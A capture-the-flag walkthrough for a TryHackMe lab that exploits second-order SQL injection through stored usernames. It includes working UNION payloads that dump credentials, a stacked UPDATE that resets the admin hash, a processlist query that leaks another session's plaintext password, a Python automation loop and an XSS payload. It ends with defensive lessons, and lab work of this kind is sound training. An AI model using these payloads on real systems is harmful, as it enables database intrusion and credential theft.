# Rabbit Hole

![106 Rabbit Hole](../assets/rabbitholeqq.jpg)

- **Room:** https://tryhackme.com/room/rabbitholeqq
- **Difficulty:** Hard
- **Duration:** 120 min
- **Type:** CTF — single vulnerable Linux machine, one flag
- **Creator:** shamollash
- **Official description:** "It's easy to fall into rabbit holes."

## Learning objectives

- Recognise second-order (stored) SQL injection: a payload saved safely at registration, then concatenated unsafely into a later query.
- Use `UNION SELECT` through a stored username and work around a 16-character display truncation with `SUBSTR`.
- Enumerate a MariaDB/MySQL schema via `information_schema` and judge which dumped data is a decoy.
- Abuse `information_schema.processlist` to observe live queries from another session sharing the same database user.
- Understand why hashing a password inside SQL leaks the plaintext to anyone who can see the running query, and why an anti-brute-force `SLEEP(5)` widens that window.

## Tools used

OpenVPN (or AttackBox), Nmap, a web browser, Python 3 with `requests` (and optionally BeautifulSoup) to automate the register → login → view cycle, and an SSH client.

## Diagrams

### The attack chain — stored payload to SSH flag

```mermaid
flowchart LR
    A[Nmap<br/>22 SSH / 80 HTTP] --> B[Register + login<br/>last-logins page]
    B --> C[Username with quote<br/>SQL error]
    C --> D[Second-order SQLi<br/>UNION via username]
    D --> E[Dump web.users<br/>MD5 hashes = decoy]
    E --> F[processlist info<br/>live admin login query]
    F --> G[Admin plaintext<br/>password leaked]
    G --> H[SSH as admin<br/>cat flag.txt]
```

*Diagram: the useful leak is not the dumped hash table but the live login query, visible while the admin bot authenticates. Diagram created for this writeup.*

### Why the obvious routes are rabbit holes

```mermaid
flowchart TD
    A[Admin logs in<br/>every minute] --> B[Stored XSS in username<br/>executes locally]
    B --> C[No callback<br/>admin is not a browser]
    A --> D[Space-padded admin<br/>looks like takeover]
    D --> E[Display logic artefact<br/>no real session]
    F[Dump users table] --> G[Admin MD5 uncracked<br/>foo/bar crack trivially]
    G --> H[Stacked UPDATE resets<br/>admin web password]
    H --> I[Web admin has<br/>no flag or features]
    F --> J[processlist during<br/>SLEEP 5 window]
    J --> K[Plaintext password<br/>SSH in]
```

*Diagram: XSS, account-takeover tricks, hash cracking, and even resetting the admin web password all dead-end; spying on the running query is the intended path. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP. Only test targets you are authorised to test.

### 1. Reconnaissance

```bash
nmap -sC -sV -Pn <TARGET_IP>
```

Only two TCP services are open: 22 SSH (OpenSSH 8.9p1) and 80 HTTP (Apache httpd 2.4.59, Debian). Optionally map a friendly name in `/etc/hosts`:

```bash
echo "<TARGET_IP> rabbithole.thm" | sudo tee -a /etc/hosts
```

The site offers **register** and **login** links and warns about anti-brute-force measures. Register any account and log in: the homepage shows "Last logins" tables — your user and `admin`, with up to five recent login timestamps each. Two observations matter:

- `admin` appears to log in every minute (an automated bot).
- Each login takes around 5+ seconds — something is deliberately sleeping.

### 2. Rabbit holes to skip

- **Stored XSS:** the registration `username` accepts markup such as `testuser</th></tr></thead><tbody></table><script>alert(1)</script>`, and it executes in your own browser. But pointing a `<script src=...>` at your server never gets a callback when admin logs in — the bot is not rendering the page in a real browser (it behaves like `curl`).
- **Space-padded account takeover:** registering ` admin` (leading space) and logging in as ` admin ` makes only admin's table appear, which looks like a takeover. It is a display artefact: SQL ignores trailing spaces when matching, while the PHP session keeps the exact posted string, so the homepage's `===` comparison hides your own row. No admin session is gained.
- **Classic login SQLi:** common login-bypass payloads on `login.php` do not work; that query is parameterised.

### 3. Second-order SQL injection via the username

Register a username containing a double quote, e.g. `test"user`, then log in. Registration and login succeed, but the homepage throws an SQL error. The vulnerable code builds the last-logins query by concatenation:

```php
$stmt_logins = $pdo->prepare('SELECT * FROM logins where username ="' . $row['username'] . '" ORDER BY login_time DESC LIMIT 0,5');
```

The username was stored safely (parameterised insert) but is later spliced into a new query inside double quotes — textbook second-order/stored SQL injection. Each payload therefore takes three steps: register the payload as a username, log in with it, then read the homepage. Automate that cycle:

```python
import re
import requests

BASE = "http://rabbithole.thm"

while True:
    username = input("\nEnter username: ").strip()
    if not username:
        continue
    data = {"username": username, "password": "root", "submit": "Submit+Query"}
    requests.post(f"{BASE}/register.php", data=data)
    resp = requests.post(f"{BASE}/login.php", data=data, allow_redirects=False)
    page = requests.get(f"{BASE}/", cookies=dict(resp.cookies)).text
    err = re.search(r"(SQLSTAT.*)", page)
    print(err.group(1) if err else page)
```

A two-column `UNION` works, and the second column is reflected in the logins table:

```sql
" UNION SELECT "col1","col2" -- -
```

### 4. Enumerating the database — and the hash decoy

Through that second column, walk `information_schema` (each line below is a username to register):

```sql
" UNION ALL SELECT 1,schema_name FROM information_schema.schemata -- -
" UNION SELECT 1,table_name FROM information_schema.tables WHERE table_schema="web" -- -
" UNION SELECT 1,column_name FROM information_schema.columns WHERE table_name="users" AND table_schema="web" -- -
" UNION SELECT 1,column_name FROM information_schema.columns WHERE table_name="logins" AND table_schema="web" -- -
```

The application database is `web`, with tables `users` (`id`, `username`, `password`, `group`) and `logins` (`username`, `login_time`). Dumping credentials hits a display limit: the page prints `substr($rowg['login_time'],0,16)`, so every reflected value is truncated to **16 characters**. Chunk longer values with `SUBSTR` in 16-character slices (the `IF(... 'empty_value' ...)` keeps empty slices from being filtered out):

```sql
" UNION ALL SELECT 1, IF(LENGTH(substr(concat(username, ":", password),1,16)) = 0, 'empty_value', substr(concat(username, ":", password),1,16)) FROM web.users -- -
" UNION ALL SELECT 1, IF(LENGTH(substr(concat(username, ":", password),17,16)) = 0, 'empty_value', substr(concat(username, ":", password),17,16)) FROM web.users -- -
" UNION ALL SELECT 1, IF(LENGTH(substr(concat(username, ":", password),33,16)) = 0, 'empty_value', substr(concat(username, ":", password),33,16)) FROM web.users -- -
```

Reassembled, the MD5 hashes crack only for the decoy users (`foo` → `rabbit`, `bar` → `hole`); the admin hash `0e3ab8e45ac1163c2343990e427c66ff` does not crack. More dead ends confirm this is the wrong tree: stacked queries are enabled, so you can even overwrite admin's hash —

```sql
"; update web.users set password='63a9f0ea7bb98050796b649e85481845' where username='admin' -- -
```

— and log in as web admin, but there is no flag and no admin-only feature. `load_file('/etc/passwd')` and `INTO OUTFILE` also fail on permissions. The flag is not in the web app; it is behind SSH, so you need admin's real (reused) password, not a reset hash.

### 5. Spying on live queries with `information_schema.processlist`

The `info` column of `information_schema.processlist` contains the text of each query currently executing. Because the app connects as one database user, your injection can see other sessions' running queries. And recall the timing: the admin bot logs in every minute, and the login query is held open for about five seconds. Build one username that unions many 16-character slices of `info` (filtering out your own query, which contains the word `info`), register it, log in, and refresh repeatedly:

```sql
" union ALL select 0,SUBSTR(info,1,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,17,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,33,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,49,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,65,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,81,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,97,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,113,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,129,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,145,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,161,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,177,16) from information_schema.processlist where info not like "%info%" union ALL select 0,SUBSTR(info,193,16) from information_schema.processlist where info not like "%info%" -- -
```

Polling the homepage every ~0.5 seconds (a small Python loop over the logged-in session works well) catches the bot mid-login. The reassembled query is the whole secret:

```sql
SELECT * from users where (username= 'admin' and password=MD5('<ADMIN_PASSWORD>') )
UNION ALL SELECT null,null,null,SLEEP(5) LIMIT 2
```

Two design choices combine fatally here:

- The password is hashed **inside** SQL (`password=MD5(?)` with the plaintext bound as a parameter), so the plaintext travels in the query text — and `processlist.info` shows bound values substituted in.
- The anti-brute-force `SLEEP(5)` (with the `rowCount() === 2` check) keeps that query "running" for five seconds every minute, giving a wide, predictable window to read it.

Read the admin plaintext password from between the quotes in your captured copy of the query.

### 6. SSH in and read the flag

The admin password is reused for SSH:

```bash
ssh admin@<TARGET_IP>
# enter the plaintext password leaked from processlist
cat flag.txt
```

**Answer — flag: Verify in lab with `cat flag.txt` after `ssh admin@<TARGET_IP>`** (the flag value is redacted in the public walkthrough, so no value is claimed here).

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | What is the flag? | Verify in lab — leak admin's plaintext password via the `information_schema.processlist` second-order SQLi above, `ssh admin@<TARGET_IP>`, then `cat flag.txt` |

Note: Verification — slug `rabbitholeqq` and the single question "What is the flag?" verified on the official room page; description "It's easy to fall into rabbit holes." matches. Caveats: only one detailed public walkthrough of this room was found, so the methodology (ports 22/80, Apache 2.4.59, `web.users`/`web.logins` schema, 16-character truncation, admin bot logging in every minute with a 5-second `SLEEP`, `processlist` leak, SSH as `admin`, `flag.txt` in the home directory) is single-source, and Hard difficulty / creator shamollash come from that same walkthrough; duration 120 min and Hard difficulty verified against the completed-room card. The flag value and the admin plaintext password are redacted there, so both are marked Verify in lab with their exact retrieval method rather than guessed. This is not the White Rabbit room and not Year of the Rabbit.

## Key takeaways

- **Parameterised inserts do not end the story.** Data stored safely can still be injected later if any downstream query concatenates it — audit every query that touches stored values, not just the entry point.
- **Display truncation is a speed bump, not a defence.** `substr(...,0,16)` forced `SUBSTR` chunking, nothing more.
- **Dumped hashes can be the decoy.** Cracking `foo`/`bar`, resetting admin's web password via stacked queries, and logging in as web admin all led nowhere; the objective sat behind SSH password reuse.
- **Never hash inside SQL.** `password=MD5(?)` puts the plaintext in the query text, where `processlist`, slow-query logs, and error messages can expose it. Hash in the application (with a proper password hash such as bcrypt/argon2) and bind only the hash.
- **Anti-brute-force delays cut both ways.** `SLEEP(5)` slowed guessing but also held the credential-bearing query open for five seconds every minute — a reliable observation window. Rate-limit at the edge instead of sleeping inside the query.
- **`processlist` visibility is sensitive.** Any SQLi in an app sharing one DB account can spy on concurrent sessions' queries. Least-privilege DB users per service and parameterised queries everywhere remove both the injection and the audience.
- **Defensive fixes:** parameterise the last-logins query, hash passwords in code with a slow KDF, drop the in-query `SLEEP`, restrict the app DB user's privileges, and do not reuse the web admin password for SSH.

## Sources

- Official room: https://tryhackme.com/room/rabbitholeqq
